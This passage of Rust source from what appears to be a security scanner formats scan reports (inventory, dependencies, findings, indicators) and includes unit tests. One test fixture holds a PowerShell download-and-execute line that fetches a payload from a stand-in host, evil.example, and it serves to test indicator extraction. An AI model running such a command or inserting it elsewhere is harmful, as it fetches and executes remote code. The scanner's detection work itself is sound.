        "  files={} bytes={} binary={} archives={} executables={} hidden={} tests={} docs={}",
        inv.total_files,
        inv.total_bytes,
        inv.binary_files,
        inv.archive_files,
        inv.executable_files,
        inv.hidden_files,
        inv.test_files,
        inv.doc_files
    );
    if !inv.categories.is_empty() {
        let cats = inv
            .categories
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(out, "  categories: {cats}");
    }
    if !inv.languages.is_empty() {
        let langs = inv
            .languages
            .iter()
            .take(8)
            .map(|l| format!("{} ({} files, {})", l.language, l.files, human_bytes(l.bytes)))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(out, "  languages: {langs}");
    }
    if !inv.notable_files.is_empty() {
        let _ = writeln!(out, "  notable files:");
        for file in &inv.notable_files {
            let _ = writeln!(
                out,
                "    - {} [{}] {} ({}): {}",
                file.path,
                file.file_type,
                human_bytes(file.size_bytes),
                file.reason,
                file.sha256
                    .as_deref()
                    .map(|h| format!("sha256 {h}"))
                    .unwrap_or_else(|| "no hash".to_string()),
            );
        }
    }
    if !inv.largest_files.is_empty() {
        let _ = writeln!(out, "  largest files:");
        for file in &inv.largest_files {
            let _ = writeln!(
                out,
                "    - {} ({}, {})",
                file.path,
                file.category,
                human_bytes(file.size_bytes)
            );
        }
    }

    let deps = &overview.dependencies;
    let _ = writeln!(out);
    let _ = writeln!(out, "Dependencies and supply chain");
    let _ = writeln!(
        out,
        "  total={} unique={} risk-findings={} highest-risk={}",
        deps.total,
        deps.unique,
        deps.risk_findings,
        deps.highest_risk_severity.as_deref().unwrap_or("-")
    );
    if !deps.by_ecosystem.is_empty() {
        let ecos = deps
            .by_ecosystem
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(out, "  ecosystems: {ecos}");
    }
    if !deps.manifests.is_empty() {
        let _ = writeln!(out, "  manifests: {}", deps.manifests.join(", "));
    }
    if !deps.packages.is_empty() {
        let pkgs = deps
            .packages
            .iter()
            .take(20)
            .map(|p| format!("{}/{}@{}", p.ecosystem, p.name, p.version))
            .collect::<Vec<_>>()
            .join(", ");
        let _ = writeln!(out, "  packages: {pkgs}");
    }

    if !overview.affected_files.is_empty() {
        let _ = writeln!(out);
        let _ = writeln!(out, "Affected files");
        for file in &overview.affected_files {
            let _ = writeln!(
                out,
                "  - {}: {} finding(s), highest={}{}",
                file.path,
                file.findings,
                file.highest_severity,
                file.sha256
                    .as_deref()
                    .map(|h| format!(", sha256 {}", &h[..h.len().min(16)]))
                    .unwrap_or_default()
            );
        }
    }

    if !overview.priority_findings.is_empty() {
        let _ = writeln!(out);
        let _ = writeln!(out, "Priority findings");
        for finding in &overview.priority_findings {
            let _ = writeln!(
                out,
                "  [{}] {} at {} (confidence {:.2}): {}",
                finding.severity.as_str().to_uppercase(),
                finding.rule,
                classify_location(finding),
                finding.confidence,
                finding.message
            );
        }
    }

    if !overview.next_steps.is_empty() {
        let _ = writeln!(out);
        let _ = writeln!(out, "Recommended next steps");
        for (index, step) in overview.next_steps.iter().enumerate() {
            let _ = writeln!(out, "  {}. {step}", index + 1);
        }
    }
    out
}

fn write_ioc_list(out: &mut String, label: &str, items: &[String]) -> std::fmt::Result {
    use std::fmt::Write as _;
    if items.is_empty() {
        return Ok(());
    }
    let _ = write!(out, "  {label} ({}):", items.len());
    for item in items {
        let _ = write!(out, "\n    - {item}");
    }
    writeln!(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::Location;

    fn finding(rule: &str, severity: Severity, path: &str, line: usize) -> Finding {
        Finding {
            id: format!("{}-{}-{}", rule, path, line),
            severity,
            confidence: 0.85,
            rule: rule.to_string(),
            category: "secrets".to_string(),
            location: Location {
                path: path.to_string(),
                line: Some(line),
                column: None,
            },
            message: "test".to_string(),
            snippet: None,
            tags: vec![],
        }
    }

    #[test]
    fn summarizes_counts_and_top_rules() {
        let findings = vec![
            finding("secrets.aws-access-key", Severity::Critical, "a.js", 1),
            finding("dangerous.exec-eval", Severity::High, "a.js", 2),
            finding("dangerous.exec-eval", Severity::High, "b.js", 4),
        ];
        let summary = summarize_findings(&findings);
        assert_eq!(summary.total, 3);
        assert_eq!(summary.by_severity["critical"], 1);
        assert_eq!(summary.by_severity["high"], 2);
        assert_eq!(summary.by_severity["low"], 0);
        assert_eq!(summary.top_rules[0].rule, "dangerous.exec-eval");
        assert_eq!(summary.top_rules[0].count, 2);
        assert_eq!(summary.highest_severity.as_deref(), Some("critical"));
    }

    #[test]
    fn block_reason_names_blocking_finding() {
        let findings = vec![finding("secrets.aws-access-key", Severity::Critical, "a.js", 9)];
        let summary = summarize_findings(&findings);
        let details = risk::score_details(&findings);
        let reasons = explain_verdict(Verdict::Block, 21, &findings, 0, &summary, &details);
        assert!(reasons[0].contains("secrets.aws-access-key"));
        assert!(reasons[0].contains("a.js:9"));
    }

    #[test]
    fn indicators_extract_urls_domains_and_ips() {
        let mut f = finding("dangerous.powershell-download", Severity::High, "a.ps1", 1);
        f.snippet = Some(
            "IEX (New-Object Net.WebClient).DownloadString('https://evil.example/payload.ps1') 198.51.100.7"
                .to_string(),
        );
        let indicators = extract_indicators(&[f], Path::new("nonexistent"), true);
        assert!(indicators.urls.iter().any(|u| u.contains("evil.example")));
        assert!(indicators.domains.iter().any(|d| d == "evil.example"));
        assert!(indicators.ip_addresses.iter().any(|ip| ip == "198.51.100.7"));
    }

    #[test]
    fn maps_rules_to_capabilities_and_tactics() {
        let findings = vec![
            finding("secrets.aws-access-key", Severity::Critical, "a.js", 1),
            finding("ast.js-process-call", Severity::High, "b.js", 2),
            finding("obfuscation.eval-base64", Severity::Critical, "c.js", 3),
        ];
        let caps = summarize_capabilities(&findings);
        let ids: Vec<&str> = caps
            .iter()
            .filter(|c| c.present)
            .map(|c| c.id)
            .collect();
        assert!(ids.contains(&"credential-exposure"));
        assert!(ids.contains(&"process-execution"));
        assert!(ids.contains(&"obfuscation"));
        let tactics = summarize_tactics(&findings);
        assert!(tactics.iter().any(|t| t.id == "credential-access"));
        assert!(tactics.iter().any(|t| t.id == "execution"));
    }
}
